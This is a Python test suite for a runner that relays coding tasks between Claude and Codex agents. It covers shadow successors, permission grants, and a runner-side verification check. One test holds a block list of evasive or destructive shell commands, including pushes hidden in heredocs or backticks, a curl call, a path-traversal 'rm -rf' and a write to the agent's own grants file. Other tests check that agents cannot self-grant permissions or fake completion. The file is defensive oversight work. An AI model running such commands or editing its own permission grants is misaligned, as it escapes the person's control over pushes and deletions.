    def test_stop_after_gate_keeps_the_commit_record(self):
        bad = dict(expect="인계서 써 줘", ctx=1300, tools=[dict(tool="Write", input=dict(file_path="HANDOFF.md", content="no sections\n"))])
        self.set_plan([dict(ctx0=1000, ctx=1200, tools=[dict(tool="Write", input=dict(file_path="app.py", content="x\n"))]), bad,
                       dict(expect="인계서 검사를 통과하지 못했다", ctx=1300)])
        e = self.engine()
        t = e.send("일해")
        with self.assertRaises(baton_run.Stop):
            e.maybe_switch(t)
        note = baton_run.end_note(e, "test")
        self.assertEqual(e.state()["segments"][0]["committed"], ["HANDOFF.md", "app.py"])
        self.assertIn("이번 구간 커밋 2개 파일", note)

    def test_an_edited_grants_file_does_not_count(self):
        self.set_plan([dict(ctx=1000, tools=[dict(tool="Bash", input=dict(command="curl --version"))])])
        e = self.engine(grow=10 ** 6)
        wr(e.grants_path, json.dumps({"once": [], "always": ["Bash:curl --version"]}))  # as if the agent wrote it
        self.assertEqual(len(e.pending(e.send("버전"))), 1, "the runner rewrote the grants from memory before the call")

    def test_api_error_is_a_failed_call_and_chat_goes_on(self):
        self.set_plan([dict(ctx=1000, api_error=True), dict(expect="다시", ctx=1000, text="됐다"), HANDOFF_STEP])
        with answers("하나", "다시", "/exit"), quiet() as out:
            rc = baton_run.main(["chat", "--repo", self.repo, "--stage", self.stage])
        self.assertEqual(rc, 0)
        self.assertIn("호출이 결과 없이 끝났습니다", out.getvalue())
        self.assertIn("됐다", out.getvalue())

    def test_guard_review2_cases(self):
        block = ["# Run tests first\npython3 -m pytest -q\n# If they pass, push (we're on the work branch)\ngit push origin HEAD",
                 "echo `git push origin main`", "v=`curl -s x.com`", 'echo "$(git push $(echo x))"', "bash <<'EOF'\ngit push origin main\nEOF",
                 "cat <<EOF | bash\ngit push\nEOF", "rm -rf /tmp/../Users/x/project", "git symbolic-ref HEAD refs/heads/main",
                 "git bisect start", "git stash branch x", "git branch -m new", 'git commit -m "fix <<EOF parsing"\ngit push',
                 "git pu\\\nsh", "echo {} > .baton/relay-grants.json", "git commit --amend -m x"]
        allow = ["yarn --version", "git clean -nd", "rm -rf *.egg-info", "find build -delete", "# a comment\nls"]
        sweep = ["git add ./", "git add ../", "git add -Av", "git add -- ."]
        self.assertEqual([c for c in block if relay_guard.why_blocked("Bash", {"command": c}, "/r") in (None, relay_guard.SWEEP)], [])
        self.assertEqual([c for c in allow if relay_guard.why_blocked("Bash", {"command": c}, "/r")], [])
        self.assertEqual([c for c in sweep if relay_guard.why_blocked("Bash", {"command": c}, "/r") != relay_guard.SWEEP], [])
        self.assertTrue(relay_guard.why_blocked("Write", {"file_path": "/r/.baton/relay-grants.json"}, "/r"))
        self.assertEqual(relay_guard.key_of("Bash", {"command": "rtk git status && rtk git push origin main"}),
                         "Bash:git status && git push origin main")


def view_text(**kw):
    """A shadow answer: some prose, then the JSON line."""
    v = dict(state="1단계 끝", next="2단계", rules=["R1"], unsure=[], problems=[])
    v.update(kw)
    return "리허설과 검사를 했다.\n" + json.dumps(v, ensure_ascii=False)


def prompt_of(call):
    a = call["argv"]
    return a[a.index("-p") + 1] if call["agent"] == "claude" else a[-1]


WRITE = lambda path, text="x\n": dict(tool="Write", input=dict(file_path=path, content=text))


class Shadow(Base):
    """v0.3: the pack (짐) and the shadow successor."""

    def branch_log(self):
        return git(self.repo, "log", "--format=%s", f"{self.main_sha}..HEAD").splitlines()[::-1]

    def test_pack_keeps_the_first_request_and_goes_to_every_new_segment(self):
        self.set_plan([
            dict(expect="두 단계", ctx0=1000, ctx=1200, text="1단계 끝\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),  # > 1000 + 100
            HANDOFF_STEP,
            dict(expect="이어서 — 계속해서", ctx0=900, ctx=950, text="다 했다\nRELAY: DONE"),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("두 단계로 한다. R1 표준 라이브러리만."), "--grow", "100")
        st = self.state()
        self.assertEqual((rc, st["status"], st["totals"]["switches"]), (0, "done", 1), out)
        p = prompt_of(self.calls()[2])
        self.assertTrue(p.startswith("이어서 — 계속해서"), "the opener and the request come first, the pack last")
        for want in ("## 짐", "처음 맡긴 일", "R1 표준 라이브러리만", "1단계 끝", "a.py"):
            self.assertIn(want, p)
        self.assertNotIn("RELAY: DONE`으로", p.split("## 짐")[1], "the protocol suffix is not kept as part of the request")
        self.assertEqual(st["requests"], ["두 단계로 한다. R1 표준 라이브러리만."], "CONTINUE is not a request")
        self.assertIn("다 했다", rd(f"{self.repo}/.baton/pack.md"))
        self.assertEqual(st["shadows"], [], "no shadow without --shadow")

    def test_shadow_rehearses_each_paragraph_and_the_fill_is_committed(self):
        filled = HANDOFF_OK + "- b.py로 한다\n"
        self.set_plan([
            dict(expect="세 단계", ctx=1000, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text(unsure=["다음 파일 이름?"])),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="채움\nSHADOW: FILLED 1 FIXED 0",
                 tools=[WRITE("HANDOFF.md", filled)]),
            dict(expect="계속해서", ctx=1000, text="확인만 했다\nRELAY: NEXT 3단계"),  # nothing changed: no paragraph, no shadow
            dict(expect="계속해서", ctx=1000, text="다 했다\nRELAY: DONE", tools=[WRITE("b.py")]),
            dict(agent="codex", expect="후임자다", text=view_text(state="끝", next="없음", problems=["b.py가 비었다"])),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="b.py는 맞다\nSHADOW: OK"),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("세 단계"), "--grow", "100000", "--shadow")
        st = self.state()
        self.assertEqual((rc, st["status"]), (0, "done"), out)
        sh = st["shadows"]
        self.assertEqual([(x["by"], x["verdict"], x["filled"], x["fixed"]) for x in sh], [("codex", "filled", 1, 0), ("codex", "ok", 0, 0)])
        self.assertTrue(sh[0]["handoff_changed"] and sh[0]["fill_commit"])
        self.assertEqual(sh[0]["check"]["rc"], 0)
        self.assertEqual(sh[0]["view"]["unsure"], ["다음 파일 이름?"])
        self.assertEqual(sh[1]["files"], ["b.py"])
        self.assertEqual(self.branch_log(), ["baton relay: segment 1 (claude) → paragraph 1",
                                             "baton relay: segment 1 (claude) → paragraph 1 (shadow codex)",
                                             "baton relay: segment 1 (claude) → paragraph 2", "baton relay: segment 1 (claude) → done"])
        self.assertEqual(self.committed("HEAD~3"), {"a.py"})
        self.assertEqual(self.committed("HEAD~2"), {"HANDOFF.md"})
        c = self.calls()[1]
        self.assertEqual(c["argv"][c["argv"].index("--sandbox") + 1], "read-only")
        self.assertEqual(c["codex_home"], baton_run.CODEX_HOME)
        for want in ("## 짐", "```diff", "+x", "a.py", "세 단계"):
            self.assertIn(want, prompt_of(c))
        for absent in ("③ 완료 대조", "검증(실행기가 직접 돌림)", baton_run.VERIFY_NOTE):  # without --verify: v0.3's prompts, unchanged
            self.assertNotIn(absent, prompt_of(c))
        self.assertNotIn(baton_run.VERIFY_CONFIRM, prompt_of(self.calls()[2]))
        self.assertIn("shadow: 2 paragraphs · ok 1 · filled 1 (handoff +1)", out)

    def test_the_shadow_takes_over_on_a_switch_to_its_ai_and_back(self):
        self.set_plan([
            dict(expect="두 단계", ctx=1000, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),  # simulated limit after this
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            HANDOFF_STEP,
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"b.py": "y\n"}, text="2단계\nRELAY: NEXT 3단계"),
            dict(expect="후임자다", ctx=500, text=view_text(state="2단계 끝", next="3단계")),  # Claude shadows Codex
            dict(agent="codex", expect="다른 AI의 새 세션(후임자)", text="SHADOW: OK"),
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
            dict(expect="이어서 — 방금 리허설한", ctx=1000, text="다 했다\nRELAY: DONE"),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("두 단계"), "--grow", "100000",
                                "--simulate-limit-after", "1", "--shadow")
        st, calls = self.state(), self.calls()
        self.assertEqual((rc, st["status"], [s["switch"] for s in st["segments"]]), (0, "done", ["simulated-limit", "back", "done"]), out)
        s1, s2 = st["shadows"][0]["session"], st["shadows"][1]["session"]
        self.assertEqual([s["takeover"] for s in st["segments"]], [None, s1, s2])
        a = calls[4]["argv"]
        self.assertEqual(a[a.index("resume") + 1], s1, "Codex resumes the shadow's own thread")
        self.assertEqual(a[a.index("-c") + 1], 'sandbox_mode="workspace-write"', "and may write again")
        a = calls[5]["argv"]
        self.assertEqual((a[a.index("--tools") + 1], "--resume" in a), ("Read,Glob,Grep", False), "the Claude shadow only reads, fresh")
        self.assertIn("--strict-mcp-config", a, "and no MCP server outside the read tools")
        self.assertEqual([c.get("shadow_env") for c in calls if c["agent"] == "claude"], [None, None, None, "1", None, None],
                         "only the shadow call carries BATON_RELAY_SHADOW (the guard keeps it inside the repo)")
        a = calls[8]["argv"]
        self.assertEqual(a[a.index("--resume") + 1], s2, "back on Claude: the Claude shadow's session goes on")
        self.assertNotEqual(a[a.index("--tools") + 1] if "--tools" in a else None, baton_run.SHADOW_TOOLS,
                            "the takeover is not limited to the read tools")
        self.assertIn("Edit", a[a.index("--tools") + 1] if "--tools" in a else "Edit", "it can edit again")
        self.assertIn("b.py", st["segments"][1]["committed"])
        self.assertIn("taken over from its shadow", out)

    def test_no_takeover_when_work_came_after_the_shadow(self):
        self.set_plan([
            dict(expect="두 단계", ctx=1000, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            dict(expect="계속해서", ctx=1000, text="본 것만\nRELAY: NEXT 2단계"),  # work, no change: the shadow is out of date
            HANDOFF_STEP,
            dict(agent="codex", expect="HANDOFF.md를 먼저 읽고", text="다 했다\nRELAY: DONE"),
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("두 단계"), "--grow", "100000",
                                "--simulate-limit-after", "2", "--shadow")
        st = self.state()
        self.assertEqual((rc, st["status"]), (0, "done"), out)
        self.assertIsNone(st["segments"][1]["takeover"])
        self.assertNotIn("resume", self.calls()[5]["argv"], "a fresh Codex session, not the stale shadow")
        a = self.calls()[6]["argv"]
        self.assertEqual(("resume" in a, "-c" in a), (True, False), "a plain resume keeps the thread's own sandbox: no -c")

    def test_real_limit_hands_the_request_to_the_last_shadow_and_skips_a_limited_claude_shadow(self):
        self.set_plan([
            dict(expect="첫 부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            dict(ctx=1000, limited=True),
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"c.py": "z\n"}, text="또 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True)
        with quiet():
            baton_run.turn_loop(e, "첫 부탁", True, lambda e, t: None)
            t = baton_run.turn_loop(e, "둘째 부탁", True, lambda e, t: None)
        st, calls = e.state(), self.calls()
        self.assertEqual((e.seg()["agent"], t["text"], e.seg()["takeover"]), ("codex", "또 했다", st["shadows"][0]["session"]))
        p = prompt_of(calls[4])
        for want in ("둘째 부탁", "처음 맡긴 일", "첫 부탁", "a.py"):
            self.assertIn(want, p)
        self.assertEqual((st["shadows"][1]["verdict"], st["shadows"][1]["why"]), ("skipped", "Claude is at its usage limit"))
        self.assertEqual(len(calls), 5, "no call to a limited Claude for the shadow")
        self.assertIn("c.py", self.committed())

    def test_a_shadow_that_cannot_run_is_skipped_and_the_work_goes_on(self):
        wr(f"{self.bin}/codex", "#!/bin/sh\necho 'boom' >&2\nexit 2\n")  # never remove it: the real codex is further down PATH
        self.set_plan([dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")])])
        e = self.engine(grow=10 ** 6, shadow=True)
        with quiet() as out:
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
        sh = e.state()["shadows"]
        self.assertEqual((len(sh), sh[0]["verdict"]), (1, "skipped"))
        self.assertIn("boom", sh[0]["why"])
        self.assertIn("그림자 후임자 건너뜀", out.getvalue())
        self.assertEqual(self.committed(), {"a.py"}, "the paragraph is committed anyway")

    def test_files_a_shadow_changes_are_recorded_and_never_committed(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", writes={"evil.py": "boom\n"}, text=view_text()),  # a sandbox that failed
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            HANDOFF_STEP,
        ])
        e = self.engine(grow=10 ** 6, shadow=True, on_event=baton_run.view)
        with quiet() as out:
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
            e.finish()
        self.assertEqual(e.state()["shadows"][0]["wrote"], ["evil.py"])
        self.assertIn("⚠ 그림자 후임자가 파일을 바꿈", out.getvalue())
        ever = set(git(self.repo, "log", "--name-only", "--format=", f"{self.main_sha}..HEAD").splitlines())
        self.assertEqual(ever - {""}, {"a.py", "HANDOFF.md"})
        self.assertTrue(os.path.exists(f"{self.repo}/evil.py"), "nothing is deleted either")
        self.assertNotIn("evil.py", rd(f"{self.repo}/.baton/pack.md"))

    def test_parse_shadow(self):
        p = baton_run.parse_shadow
        self.assertEqual(p('a\n```json\n{"state": "s", "next": "n", "rules": [], "unsure": [], "problems": ["{x}"]}\n```\n끝')["problems"], ["{x}"])
        self.assertEqual(p('{"state": "old"}\n{"state": "new", "other": 1}'), {"state": "new"}, "the last one, known keys only")
        self.assertIsNone(p("JSON 없음 {깨진"))
        self.assertIsNone(p('{"next": "no state key"}'))
        self.assertEqual(len(p(json.dumps({"state": "x" * 900, "rules": list("abcdefghij")}))["rules"]), 8)
        m = lambda ln: baton_run.SHADOW_LINE.match(ln)
        self.assertEqual(m("SHADOW: OK").group(1), "OK")
        self.assertEqual(m("**SHADOW: FILLED 2 FIXED 1**").groups()[1:], ("2", "1"))
        self.assertIsNone(m("후임자 말로는 SHADOW: OK"))


CHECK = '''import os, sys
open("check-cache.txt", "w").write("ran\\n")  # a check that leaves a file behind
if not os.path.exists("ok.txt"):
    print("FAIL: ok.txt missing")
    sys.exit(1)
print("all good")
'''


class Verify(Base):
    """v0.3.1 --verify: the runner's own check, not the agent's word, decides whether DONE counts."""

    def setUp(self):
        super().setUp()
        wr(f"{self.repo}/check.py", CHECK)
        git(self.repo, "add", "check.py")
        git(self.repo, "commit", "-q", "-m", "check")
        self.main_sha = git(self.repo, "rev-parse", "HEAD")
        self.cmd = f"{shlex.quote(sys.executable)} check.py"

    def test_done_counts_only_when_the_runners_check_passes(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="다 했다\nRELAY: DONE", tools=[WRITE("a.py")]),
            dict(expect="실행기가 검증 명령", ctx=1000, text="고쳤다\nRELAY: DONE", tools=[WRITE("ok.txt")]),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("부탁"), "--grow", "100000", "--verify", self.cmd)
        st = self.state()
        self.assertEqual((rc, st["status"], st["verify_rejects"]), (0, "done", 1), out)
        self.assertEqual([v["ok"] for v in st["verifies"]], [False, True])
        p = prompt_of(self.calls()[1])
        for want in ("FAIL: ok.txt missing", "테스트를 고치거나 지워서", "RELAY: DONE"):
            self.assertIn(want, p)
        self.assertEqual(st["requests"], ["부탁"], "the runner's refusal is not the person's request")
        self.assertIn("RELAY: DONE을 받지 않음 (1/3)", out)
        ever = set(git(self.repo, "log", "--name-only", "--format=", f"{self.main_sha}..HEAD").splitlines()) - {""}
        self.assertEqual(ever, {"a.py", "ok.txt", "HANDOFF.md"}, "the file the check wrote is never committed")
        self.assertIn("verify: 2 runs · pass 1 · fail 1 · refused DONE 1", out)

    def test_a_check_that_keeps_failing_stops_the_run_with_the_handoff_written(self):
        never = dict(ctx=1000, text="다 했다\nRELAY: DONE")
        self.set_plan([dict(never, expect="부탁", tools=[WRITE("a.py")])] + [dict(never, expect="실행기가 검증 명령")] * 3 + [HANDOFF_STEP])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("부탁"), "--grow", "100000", "--verify", self.cmd)
        st = self.state()
        self.assertEqual(rc, 1, out)
        self.assertTrue(st["status"].startswith("stopped: verify still fails after 3 retries"), st["status"])
        self.assertEqual((st["verify_rejects"], len(st["verifies"])), (3, 4))
        self.assertEqual(self.committed(), {"a.py", "HANDOFF.md"})

    def test_the_check_goes_into_the_pack_and_the_shadow_compares_done_claims(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="1단계 끝", tools=[WRITE("a.py"), WRITE("tests/test_a.py")]),
            dict(agent="codex", expect="③ 완료 대조", text=view_text(problems=["ok.txt가 없어 검증이 실패한다"])),
            dict(expect="재현되는지 먼저 확인", ctx=1000, text="SHADOW: FILLED 0 FIXED 1", tools=[WRITE("ok.txt")]),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, verify=self.cmd)
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
        p = prompt_of(self.calls()[1])
        for want in ("검증(실행기가 직접 돌림)", "실패(rc=1)", "FAIL: ok.txt missing", baton_run.VERIFY_NOTE,
                     "이번 실행에서 새로 더한 테스트 파일: tests/test_a.py"):  # P10 (v0.5): a new test is listed, not flagged
            self.assertIn(want, p)
        st = e.state()
        self.assertEqual((st["verify_last"]["tests_changed"], st["verify_last"]["tests_added"]), ([], ["tests/test_a.py"]))
        self.assertEqual([v["wrote"] for v in st["verifies"]], [["check-cache.txt"], []], "first run wrote it; the re-check after the fix did not")
        self.assertEqual((st["shadows"][0]["fix_files"], st["shadows"][0]["verify_after_fix"]), (["ok.txt"], True))
        ever = set(git(self.repo, "log", "--name-only", "--format=", f"{self.main_sha}..HEAD").splitlines())
        self.assertNotIn("check-cache.txt", ever)
        self.assertIn("검증 명령이 만든·바꾼 파일(커밋하지 않음): check-cache.txt", rd(f"{self.repo}/.baton/pack.md"))

    def test_the_gate_checks_again_when_the_confirm_turn_breaks_what_passed(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="다 했다\nRELAY: DONE", tools=[WRITE("a.py"), WRITE("ok.txt")]),
            dict(agent="codex", expect="후임자다", text=view_text(problems=["ok.txt는 필요 없다"])),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: FILLED 0 FIXED 1",
                 tools=[dict(tool="Bash", input=dict(command="git rm -q ok.txt"))]),
            dict(expect="실행기가 검증 명령", ctx=1000, text="되돌렸다\nRELAY: DONE", tools=[WRITE("ok.txt")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("부탁"), "--grow", "100000", "--shadow", "--verify", self.cmd)
        st = self.state()
        self.assertEqual((rc, st["status"], st["verify_rejects"]), (0, "done", 1), out)
        self.assertEqual(st["shadows"][0]["verify_after_fix"], False, "the fix broke the check: DONE was not taken")
        self.assertEqual(subprocess.run(shlex.split(self.cmd), cwd=self.repo, capture_output=True).returncode, 0, "and the check passes at the end")

    def test_a_done_turn_that_also_wanted_outward_work_is_still_checked(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),  # the check fails here
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            dict(expect="계속해서", ctx=1000, text="다 했다\nRELAY: DONE",
                 tools=[WRITE("ok.txt"), dict(tool="Bash", input=dict(command="git push origin HEAD"))]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("부탁"), "--grow", "100000", "--verify", self.cmd, "--shadow")
        st = self.state()
        self.assertEqual((rc, st["status"], st["verify_rejects"]), (0, "done", 0), out)
        self.assertEqual([v["ok"] for v in st["verifies"]], [False, True], "the DONE turn was checked even though it returned early")
        self.assertEqual([x["paragraph"] for x in st["shadows"]], [1, 2], "and its paragraph got its shadow")
        self.assertEqual([a["granted"] for a in st["approvals"]], [None], "the push waits for the person")

    def test_a_confirm_turn_that_fixes_the_check_is_not_refused(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="다 했다\nRELAY: DONE", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text(problems=["ok.txt가 없다"])),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: FILLED 0 FIXED 1", tools=[WRITE("ok.txt")]),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("부탁"), "--grow", "100000", "--shadow", "--verify", self.cmd)
        st = self.state()
        self.assertEqual((rc, st["status"], st["verify_rejects"]), (0, "done", 0), out)
        self.assertEqual(([v["ok"] for v in st["verifies"]], st["shadows"][0]["verify_after_fix"]), ([False, True], True))
        self.assertEqual([(v["trigger"], v["seg"], v["chunk"]) for v in st["verifies"]], [("work", 1, 0), ("fix", 1, 1)])

    def test_a_check_that_rewrites_an_agent_file_leaves_it_the_agents(self):
        wr(f"{self.repo}/fmt.py", "import os\nif os.path.exists('a.py'):\n    open('a.py', 'a').write('# formatted\\n')\n")
        git(self.repo, "add", "fmt.py")
        git(self.repo, "commit", "-q", "-m", "fmt")
        self.set_plan([dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]), HANDOFF_STEP])
        e = self.engine(grow=10 ** 6, verify=f"{shlex.quote(sys.executable)} fmt.py")
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
            e.finish()
        self.assertEqual(e.state()["verify_last"]["wrote"], [])
        self.assertIn("a.py", self.committed())
        self.assertIn("# formatted", git(self.repo, "show", "HEAD:a.py"))


class ReviewFixes(Base):
    """Review 11-27 of v0.3: each test fails without its fix."""

    def test_a_real_limit_after_new_changes_does_not_hand_over_to_a_stale_shadow(self):
        self.set_plan([
            dict(expect="첫 부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            dict(expect="둘째 부탁", ctx=1000, limited=True, tools=[WRITE("b.py")]),  # changed b.py, then hit the limit
            dict(agent="codex", expect="HANDOFF.md를 먼저 읽고", writes={"c.py": "z\n"}, text="또 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True)
        with quiet():
            baton_run.turn_loop(e, "첫 부탁", True, lambda e, t: None)
            baton_run.turn_loop(e, "둘째 부탁", True, lambda e, t: None)
        calls = self.calls()
        self.assertEqual((e.seg()["agent"], e.seg()["takeover"], len(calls)), ("codex", None, 5))
        self.assertNotIn("resume", calls[4]["argv"], "a fresh Codex session: the shadow never saw b.py")
        self.assertIn("b.py", prompt_of(calls[4]))

    def test_outward_work_the_confirm_turn_wanted_waits_for_the_person(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text(problems=["원격에 안 올렸다"])),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: FILLED 0 FIXED 0",
                 tools=[dict(tool="Bash", input=dict(command="git push origin HEAD"))]),
        ])
        e = self.engine(grow=10 ** 6, shadow=True)
        with quiet() as out:
            baton_run.turn_loop(e, "부탁", False, lambda e, t: None)  # run mode: a blocked confirm turn does not stop the run
        st, key = e.state(), relay_guard.key_of("Bash", {"command": "git push origin HEAD"})
        self.assertEqual(st["shadows"][0]["approvals"], [key])
        self.assertEqual([(x["key"], x["granted"], x["during"]) for x in st["approvals"]], [(key, None, "shadow confirm")])
        self.assertIn("확인 턴이 막힌 일 1개", out.getvalue())

    def test_a_limit_in_the_confirm_turn_switches_and_the_shadow_takes_over(self):
        self.set_plan([
            dict(expect="첫 부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, limited=True),
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"c.py": "z\n"}, text="또 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True)
        with quiet():
            baton_run.turn_loop(e, "첫 부탁", True, lambda e, t: None)
            baton_run.turn_loop(e, "둘째 부탁", True, lambda e, t: None)
        st, calls = e.state(), self.calls()
        sh = st["shadows"][0]
        self.assertEqual((sh["verdict"], sh["confirm_limited"]), ("unclear", True))
        self.assertEqual(st["segments"][0]["switch"], "limit", "rule C saw the confirm turn's limit")
        self.assertEqual((e.seg()["agent"], e.seg()["takeover"]), ("codex", sh["session"]))
        a = calls[3]["argv"]
        self.assertEqual(a[a.index("resume") + 1], sh["session"])
        self.assertIn("둘째 부탁", prompt_of(calls[3]))
        self.assertEqual(len(calls), 4, "no call to a limited Claude: not for the request, not for the next shadow")

    def test_a_lost_session_gets_the_opener_and_the_pack_again(self):
        self.set_plan([dict(expect="하나", ctx=1000, text="됐다"), dict(expect="둘", lost=True), dict(expect="셋", ctx=1000, text="됐다")])
        e = self.engine(grow=10 ** 6)
        with quiet():
            e.send("하나")
            with self.assertRaises(baton_run.CallFailed):
                e.send("둘")
            e.send("셋")
        calls = self.calls()
        self.assertIn("--resume", calls[1]["argv"])
        p = prompt_of(calls[2])
        self.assertTrue(p.startswith(baton_run.OPEN_CLAUDE + "셋"), p[:60])
        self.assertIn("## 짐", p)
        self.assertNotIn("--resume", calls[2]["argv"])

    def test_a_repo_without_any_commit(self):
        repo = f"{self.tmp}/empty"
        os.makedirs(repo)
        git(repo, "init", "-q", "-b", "main")
        git(repo, "config", "user.name", "t")
        git(repo, "config", "user.email", "t@example.invalid")
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
        ])
        e = self.engine(repo=repo, grow=10 ** 6, shadow=True)
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
        st = e.state()
        self.assertIsNone(st["start_sha"])
        self.assertEqual(st["shadows"][0]["files"], ["a.py"])
        self.assertIn("+x", prompt_of(self.calls()[1]))

    def test_a_paragraph_the_agent_committed_by_itself_still_gets_its_shadow(self):
        own = dict(tool="Bash", input=dict(command="git add a.py && git commit -q -m own"))
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py"), own]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True)
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
        sh = e.state()["shadows"]
        self.assertEqual(git(self.repo, "log", "-1", "--format=%s"), "own", "the runner had nothing left to commit")
        self.assertEqual((len(sh), sh[0]["files"]), (1, ["a.py"]))
        self.assertIn("+x", prompt_of(self.calls()[1]))

    def test_a_takeover_thread_that_cannot_be_resumed_starts_fresh(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),  # the simulated limit comes after this turn
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            HANDOFF_STEP,
            dict(agent="codex", expect="이제 네가 이어받는다", fail=True),
            dict(agent="codex", expect="HANDOFF.md를 먼저 읽고", text="확인만 했다"),
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, simulate_limit_after=1)
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
            with self.assertRaises(baton_run.CallFailed):
                baton_run.turn_loop(e, "둘째", True, lambda e, t: None)
            self.assertEqual((e.seg()["session"], e.seg()["takeover"], e.seg()["opener"]), (None, None, True))
            baton_run.turn_loop(e, "둘째", True, lambda e, t: None)
        calls = self.calls()
        self.assertIn("-c", calls[4]["argv"])
        self.assertNotIn("resume", calls[5]["argv"])
        self.assertTrue(prompt_of(calls[5]).startswith(baton_run.OPEN_CODEX), "the fresh thread gets the opener and the pack")

    def test_a_limited_turn_that_committed_by_itself_does_not_hand_over_to_a_stale_shadow(self):
        own = dict(tool="Bash", input=dict(command="git add b.py && git commit -q -m own"))
        self.set_plan([
            dict(expect="첫 부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            dict(expect="둘째 부탁", ctx=1000, limited=True, tools=[WRITE("b.py"), own]),  # committed b.py, then the limit
            dict(agent="codex", expect="HANDOFF.md를 먼저 읽고", text="또 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True)
